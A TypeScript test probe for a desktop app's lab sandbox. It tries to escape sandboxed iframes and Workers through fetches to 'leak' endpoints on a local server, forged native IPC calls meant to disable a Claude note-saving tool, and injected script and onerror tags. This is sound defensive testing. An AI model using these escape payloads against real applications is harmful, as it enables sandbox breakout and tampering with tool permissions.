// 实验沙箱的隔离探针（只在开发模式的前端里，VITE_PITH_PERF=lab 打开）：在真 App 的窗口里测沙箱 iframe 加 Worker。
// 结果和「逃出去」的请求都打到本机 7788（scripts/lab-probe.sh 起的小服务）。怎么跑见 docs/testing.md「实验沙箱探针」。
import { api } from "@/shared/ipc";
import { NO_STILL, labDocument } from "@/lab/document";
import runawayCanvas from "../../src-tauri/src/lab/fixtures/runaway/canvas.js?raw";
import runawaySpec from "../../src-tauri/src/lab/fixtures/runaway/spec.json?raw";

const HOST = "http://127.0.0.1:7788";
const wait = (ms: number) => new Promise((r) => setTimeout(r, ms));
const CSP = "default-src 'none'; script-src 'unsafe-inline'; worker-src blob:; style-src 'unsafe-inline'; img-src data: blob:; base-uri 'none'; form-action 'none'";

/** 在沙箱 iframe 里跑一段脚本，等它用 `done(结果)` 交回；超时交回 "timeout" */
function inFrame(script: string, { csp = CSP as string | null, ms = 6000 } = {}): Promise<unknown> {
  return new Promise((resolve) => {
    const frame = document.createElement("iframe");
    frame.setAttribute("sandbox", "allow-scripts");
    frame.style.cssText = "position:fixed;left:0;bottom:0;width:200px;height:80px;z-index:9";
    const meta = csp === null ? "" : `<meta http-equiv="Content-Security-Policy" content="${csp}">`;
    const end = (value: unknown) => {
      clearTimeout(timer);
      window.removeEventListener("message", on);
      frame.remove();
      resolve(value);
    };
    const on = (e: MessageEvent) => {
      if (e.source === frame.contentWindow) end({ origin: e.origin, ...(e.data as object) });
    };
    const timer = setTimeout(() => end("timeout"), ms);
    window.addEventListener("message", on);
    frame.srcdoc = `<!doctype html><html><head>${meta}<meta charset="utf-8"></head><body><script>
const done = (v) => parent.postMessage(v, "*");
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const tried = async (f) => { try { return ["ok", String(await f()).slice(0, 80)]; } catch (e) { return ["blocked", e.name]; } };
const spawn = (src) => new Worker(URL.createObjectURL(new Blob([src], { type: "text/javascript" })));
const ask = (w, m, ms) => new Promise((r) => { const t = setTimeout(() => r("timeout"), ms); w.onmessage = (e) => { clearTimeout(t); r(e.data); }; w.onerror = () => { clearTimeout(t); r("error"); }; w.postMessage(m); });
(async () => { ${script} })().catch((e) => done({ threw: String(e) }));
</script></body></html>`;
    document.body.append(frame);
  });
}

/** 死循环的 Worker：iframe 和父页面照常，terminate 以后重建能用 */
const WATCHDOG = `
const src = "onmessage = (e) => { if (e.data === 'spin') while (true) {} ; postMessage(e.data * 2); }";
const a = spawn(src);
const first = await ask(a, 21, 2000);
const t0 = performance.now();
a.postMessage("spin");
let ticks = 0;
const beat = setInterval(() => ticks++, 50);
const stuck = await ask(a, 1, 1000);
clearInterval(beat);
const t1 = performance.now();
a.terminate();
const b = spawn(src);
const again = await ask(b, 4, 2000);
done({ first, stuck, ticks, again, rebuildMs: Math.round(performance.now() - t1), spunMs: Math.round(t1 - t0) });`;

const REACH = `
const reach = {
  fetch: await tried(() => fetch("${HOST}/leak-fetch", { mode: "no-cors" })),
  image: await tried(() => new Promise((ok, no) => { const i = new Image(); i.onload = () => ok("loaded"); i.onerror = () => no(new Error("img")); i.src = "${HOST}/leak-img.png"; })),
  storage: await tried(() => localStorage.length),
  parentDom: await tried(() => parent.document.title),
  tauri: typeof window.__TAURI_INTERNALS__,
  popup: await tried(() => String(window.open("${HOST}/leak-popup"))),
  top: await tried(() => { top.location = "${HOST}/leak-top"; return "assigned"; }),
  rtc: typeof RTCPeerConnection,
  ipcPort: typeof window.webkit?.messageHandlers?.ipc,
};
const w = spawn("onmessage = async () => { const t = async (f) => { try { return ['ok', String(await f()).slice(0, 160)]; } catch (e) { return ['blocked', e.name]; } };" +
  "postMessage({ window: typeof window, webkit: typeof webkit, tauri: typeof __TAURI_INTERNALS__, rtc: typeof RTCPeerConnection, canvas: typeof OffscreenCanvas," +
  "fetch: await t(() => fetch('${HOST}/leak-worker', { mode: 'no-cors' })), ipc: await t(() => fetch('ipc://localhost/app_info', { method: 'POST' })), imports: await t(() => importScripts('${HOST}/leak-import.js')) }); }");
done({ reach, worker: await ask(w, 0, 4000) });`;

/** 直接敲原生的口子：想把 Claude 的「存笔记」关掉 */
const knock = (cmd: string) => `
const port = window.webkit?.messageHandlers?.ipc;
const body = (extra) => JSON.stringify({ cmd: "${cmd}", callback: 1, error: 2, payload: { family: "claude", tool: "pith_save_note", value: false }, options: {}, ...extra });
const posts = {
  missing: await tried(() => { port.postMessage(body({})); return "sent"; }),
  wrong: await tried(() => { port.postMessage(body({ __TAURI_INVOKE_KEY__: "x".repeat(20) })); return "sent"; }),
  garbage: await tried(() => { port.postMessage("{not json"); port.postMessage(""); return "sent"; }),
  object: await tried(() => { port.postMessage({ cmd: "${cmd}" }); return "sent"; }),
};
const hit = (headers) => tried(async () => { const r = await fetch("ipc://localhost/${cmd}", { method: "POST", headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", ...headers }, body: JSON.stringify({ family: "claude", tool: "pith_save_note", value: false }) }); return r.status + " " + (await r.text()); });
const fetches = { missing: await hit({}), wrong: await hit({ "Tauri-Invoke-Key": "x".repeat(20) }) };
await wait(600);
done({ posts, fetches });`;

const jump = (path: string) => `setTimeout(() => done({ stayed: true }), 900); location.href = "${HOST}/${path}";`;

/** 真的外壳：把这份实验放进和 LabFrame 一样的沙箱，听 `ms` 毫秒它说了什么 */
async function inShell(change: (spec: ReturnType<typeof JSON.parse>) => void, canvas: string, ms: number) {
  const spec = JSON.parse(runawaySpec);
  change(spec);
  const frame = document.createElement("iframe");
  frame.setAttribute("sandbox", "allow-scripts");
  frame.style.cssText = "position:fixed;inset:0;width:900px;height:600px;z-index:9";
  const said: unknown[] = [];
  const on = (e: MessageEvent) => {
    if (e.source !== frame.contentWindow) return;
    // 就绪了就要一张静态图：和导出走同一条
    if (e.data?.type === "ready") frame.contentWindow?.postMessage({ lab: "probe", type: "still", id: 1 }, "*");
    said.push(e.data?.type === "still" ? { type: "still", still: String(e.data.svg).slice(0, 160) } : { type: e.data?.type, message: e.data?.message, escaped: e.data?.escaped });
  };
  window.addEventListener("message", on);
  frame.srcdoc = await labDocument({ spec, canvas, session: "probe", still: NO_STILL, palette: "paper-sea", theme: "light" });
  document.body.append(frame);
  await wait(ms);
  window.removeEventListener("message", on);
  frame.remove();
  return said;
}

/** 绕过检查器塞进来的坏画布：标签、事件、外链，和 Worker 里够得着的口子 */
const EVIL = `const reach = [typeof fetch, typeof postMessage, typeof importScripts, typeof Worker, typeof XMLHttpRequest, typeof WebSocket].join();
function compute() { return { reach }; }
function draw(s) { return '<svg viewBox="0 0 720 480"><text>' + s.reach + '</text>BAD</svg>'; }`;
const BAD = `<image href="${HOST}/leak-svg.png" onerror="parent.postMessage({escaped:1},\\'*\\')"/><script>parent.postMessage({escaped:2},\\'*\\')<\\/script>`;
const TAGS = `</script><script>parent.postMessage({escaped:3},"*")</script><img src="${HOST}/leak-title.png" onerror='parent.postMessage({escaped:4},"*")'>`;

async function noteTool(): Promise<boolean | undefined> {
  const matrix = await api.pithToolsMatrix();
  return matrix.groups.flatMap((g) => g.tools).find((t) => t.name === "pith_save_note")?.cells.find((c) => c.family === "claude")?.enabled;
}

export async function runLabProbe() {
  // 每一步先报一声：卡在哪一步看得出来
  const out = new Proxy({} as Record<string, unknown>, {
    set(target, key, value) {
      target[String(key)] = value;
      void fetch(`${HOST}/step`, { method: "POST", body: JSON.stringify({ [String(key)]: value }) }).catch(() => {});
      return true;
    },
  });
  try {
    await steps(out);
  } catch (e) {
    out.threw = String(e);
  }
  await fetch(`${HOST}/result`, { method: "POST", body: "完" }).catch(() => {});
}

async function steps(out: Record<string, unknown>) {
  await wait(500);
  out.where = { agent: navigator.userAgent, origin: location.origin, dev: (await api.appInfo()).isDev };
  // 对照：正经的调用改得动，改完放回
  await api.pithToolsSet("claude", "pith_save_note", false);
  const changed = await noteTool();
  await api.pithToolsSet("claude", "pith_save_note", true);
  out.control = { changed, restored: await noteTool() };

  let beats = 0;
  const beat = setInterval(() => beats++, 50);
  out.watchdog = await inFrame(WATCHDOG);
  clearInterval(beat);
  out.parentBeats = beats;

  out.reach = await inFrame(REACH, { ms: 9000 });
  out.knock = await inFrame(knock("pith_tools_set"));
  out.knockNoCsp = await inFrame(knock("pith_tools_set"), { csp: null });
  out.afterKnock = { enabled: await noteTool() };

  // 真的外壳：声明和画布里夹的标签都不执行；一上来就死循环的停得下来，主页面照常
  out.shellText = await inShell((s) => { s.title = s.goal = TAGS; }, EVIL.replace("BAD", ""), 2500);
  out.shellBad = await inShell(() => {}, EVIL.replace("BAD", BAD), 2500);
  // 后台窗口的定时器会被压到一秒一次，用 MessageChannel 量主线程最久一次没空
  const pump = new MessageChannel();
  let worst = 0;
  let last = performance.now();
  pump.port1.onmessage = () => {
    worst = Math.max(worst, performance.now() - last);
    last = performance.now();
    pump.port2.postMessage(0);
  };
  pump.port2.postMessage(0);
  out.shellRunaway = await inShell((s) => { s.params[0].default = 7; }, runawayCanvas, 8000);
  pump.port1.close();
  out.shellWorstGapMs = Math.round(worst);

  // 往外跳：主页面的 frame-src 'none'（index.html）拦着
  out.jump = await inFrame(jump("jump"), { ms: 3000 });
  out.jumpData = await inFrame(`setTimeout(() => done({ stayed: true }), 900); location.href = "data:text/html,<script>parent.postMessage({ escaped: 'data' }, '*')<\\/script>";`, { ms: 3000 });
  out.alive = { enabled: await noteTool(), info: Boolean((await api.appInfo()).appVersion) };
}
